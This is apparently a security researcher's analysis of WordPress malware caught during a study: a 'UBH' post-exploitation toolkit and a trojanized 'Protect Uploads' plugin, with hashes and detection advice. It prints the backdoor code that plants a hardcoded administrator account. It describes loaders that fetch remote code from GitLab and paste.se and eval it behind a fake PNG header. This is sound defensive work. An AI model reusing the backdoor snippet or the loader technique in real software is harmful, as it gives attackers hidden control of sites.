# Attacker Tooling Recovered

Analysis of the tools and toolkits we recovered from attacker uploads during the study. Enough detail to detect and block these tools; no binaries are republished.

Five unique payloads (eight total uploads, some re-uploads of identical files):

| SHA-256 (short) | filename | size | type |
|---|---|---|---|
| `25026a2788a8b7e4` | `ubh.zip` | 267 KB | zip bundle — full post-exploitation toolkit |
| `021cc19f56bfc7de` | `wordpressunauthorized.zip` | 46 KB | zip — trojanized WordPress plugin |
| `1ccf18cebfa4fbdf` | `zeddplugins.zip` | 7 KB | zip — very small, unknown composition |
| `945cb29c1f700218` | `CDX2.php` | 464 B | single PHP file |
| `457b43fe4102b2f1` | `temp.zip` | 293 KB | zip — likely UBH variant, unanalyzed |

Full hashes in [../iocs/hashes.txt](../iocs/hashes.txt).

---

## 1. UBH toolkit (`ubh.zip` — 267 KB)

**SHA-256:** `25026a2788a8b7e48f4e3a855500b5e3f35840cec53d4d40ad887006a55e7358`

A self-branded "UBH" ("United Bangladeshi Hackers") post-exploitation toolkit. 14 PHP files bundled as a zip that is unpacked into a compromised WordPress site's plugin directory.

### Components

| file | approx. size | function | credited author |
|---|---|---|---|
| `ubh.php` | small | WP plugin loader — defines the backdoor admin user via `wp_insert_user` | Prappo Prince |
| `con.php` | 361 KB | the web console — full-featured file manager, command runner, database browser, reverse shell launcher | UBH CSU |
| `up.php` | small | file uploader endpoint — unrestricted multipart upload | — |
| `sym.php` | small | symlink exploit for shared-hosting — creates `../../etc/passwd` style symlinks to read other customers' files | — |
| `symwp.php` | small | symlink variant specifically for WordPress multi-tenant environments | — |
| `smtp.php` | medium | SMTP credential stealer and bulk-send tool | Bksmile / RooTTN |
| `whm.php` | medium | WHM/cPanel credential cracker | N!nj@ X / TCA |
| `tp.php` | small | paste.se C2 loader — fetches from `5e507815ca3d02d5.paste.se/raw` | — |
| `g.php` | small | SMTP test utility | — |
| `if.php` | small | server fingerprint (phpinfo-style) | — |

### Plugin header (`ubh.php`)

```
Plugin Name: UBH
Plugin URI:  ubhteam.org
Description: WordPress Extension
Version:     1.0
Author:      Prappo Prince
Author URI:  prappo-prince.me
```

### Backdoor behavior

On plugin activation, `ubh.php` runs:

```php
wp_insert_user(array(
    'user_login'     => 'root',
    'user_pass'      => 'AdolfHitler88.3123',
    'user_email'     => 'livewire31@proton.me',
    'role'           => 'administrator',
));
```

(The credential string is present verbatim in the plugin; the hash of the plugin matches across multiple uploads to our sensor.)

### Why this is interesting

The toolkit is a **credited collection** — different tools credit different authors in their file headers. That pattern is consistent with an operator who has assembled a bundle from a closed community (warez forums, Telegram groups, private sharing) rather than one person writing the whole thing from scratch. The names `Bksmile`, `RooTTN`, `N!nj@ X`, `TCA`, `Prappo Prince` likely correspond to separate contributors, not to one person with multiple aliases.

### Detection

- **Block any plugin upload matching this SHA-256.** It is not a legitimate plugin under any circumstance.
- **Alert on `wp_insert_user` calls from plugin activation code** where the email matches `livewire31@proton.me`.
- **Match outbound HTTP from PHP processes to `paste.se/raw`.** Legitimate plugins do not phone home to pastebins.

---

## 2. Trojanized "Protect Uploads" plugin (`wordpressunauthorized.zip` — 46 KB)

**SHA-256:** `021cc19f56bfc7deaa14c4ce9081dcd393895342392339a4577297b1355cc7a5`

A legitimate public WordPress plugin ("Protect Uploads," originally published in 2020) with four malicious files injected **in September 2025**. The injection date is from the file mtimes inside the zip.

### Malicious files injected

| file | size | function |
|---|---|---|
| `wp.php` | ~2 KB | Chinese-language PHP loader — pulls from `gitlab.com/mrgithub89-group/*` via `img_load.php` |
| `wp-assistanty.php` | ~2 KB | second loader — uses `pngoptimazie.php` as the fetch target (fallback) |
| `index.php` | ~2 KB | third loader — same logic, different filename for defensive-bypass |
| `wp-asin.php` | 24 KB | AJAX web shell with file browser UI — in English, comments in Bengali |

### Loader behavior

All three loader files (`wp.php`, `wp-assistanty.php`, `index.php`) do structurally the same thing:

```
1. Output a fake PNG file header (\x89PNG\r\n\x1a\n) to the HTTP response
2. Attempt to fetch code from gitlab.com/mrgithub89-group/mrgithub89-projectaa/-/raw/main/img_load.php
3. If that fails, fall back to pngoptimazie.php at the same host
4. If both fail, fall back to a base64-decoded string baked into the file
5. Call @eval() on the result
```

The fake PNG header evades content-type sniffing by some intrusion-detection systems and some WAF rules that check whether a text response is masquerading as a binary. The `@` suppresses errors so the site continues to look healthy even if the eval fails.

### Why the two-stage split matters

The loader is the persistent implant. The payload delivered via `@eval()` is fetched at request time. That means:

- **Takedown of the payload host** (which GitLab has now done) does not remove the backdoor. The loader is still present on compromised sites, just currently idle.
- **Forensic hash matching** against `021cc19f...` identifies infected sites even after the loader's C2 is dead.
- **The payload author and the loader author are not necessarily the same party.** The loader is generic infrastructure; the payload served could be anything.

### Detection

- Match the file hashes on plugin upload.
- Static scan for PHP files that begin by outputting `\x89PNG` bytes and then call `@eval()` on fetched content — a very unusual combination for legitimate plugins.

---

## 3. `zeddplugins.zip` (7 KB)

**SHA-256:** `1ccf18cebfa4fbdfc3188b249b2101a8a20d8041220c7c2f22b051a339b7e9e0`

Very small zip file. Uploaded once from an Indonesian IPv6 (`2001:448a::/32`) on 2026-04-02 alongside `CDX2.php` (see below). Not analyzed in depth — too small to contain a full toolkit, likely a plugin loader similar to `wordpressunauthorized.zip` but not yet unpacked. Left for future research.

---

## 4. `CDX2.php` (464 bytes)

**SHA-256:** `945cb29c1f70021803882e4e5ea185516fce7c535badb75eb6691d81ceef78e6`

Single PHP file, 464 bytes. Uploaded alongside `zeddplugins.zip` on 2026-04-02 from `2001:448a:1082:6143:8910:2bca:365b:57d8` (Indonesia). Not yet analyzed. The small size and bare `.php` upload path is consistent with a reconnaissance probe rather than a payload drop — possibly a tiny web shell ("china chopper" style) or a eval-backdoor one-liner. A researcher with a copy should unpack and publish findings.

---

## 5. `temp.zip` (293 KB)

**SHA-256:** `457b43fe4102b2f13d1e162237b31631ac7c0e09ec35883923a1e864a8bde94c`

Uploaded 2026-04-16 from `2001:448a:2040:3fa8:e935:2d0f:268b:cb01` (Indonesia). Size is close to `ubh.zip` (267 KB) — likely a variant or successor. Not yet analyzed. The name `temp.zip` is generic enough to be a placeholder filename from an operator who didn't rename their working file.

## Actionable summary for defenders

The most useful artifact from this study is the SHA-256 list. Five hashes, three confirmed malicious, two probably malicious. Add them to your plugin-upload detection, file-integrity monitoring, or EDR hash blocklist.

```
25026a2788a8b7e48f4e3a855500b5e3f35840cec53d4d40ad887006a55e7358   ubh.zip
021cc19f56bfc7deaa14c4ce9081dcd393895342392339a4577297b1355cc7a5   wordpressunauthorized.zip
1ccf18cebfa4fbdfc3188b249b2101a8a20d8041220c7c2f22b051a339b7e9e0   zeddplugins.zip
945cb29c1f70021803882e4e5ea185516fce7c535badb75eb6691d81ceef78e6   CDX2.php
457b43fe4102b2f13d1e162237b31631ac7c0e09ec35883923a1e864a8bde94c   temp.zip
```

Same list machine-readable in [../iocs/hashes.txt](../iocs/hashes.txt).
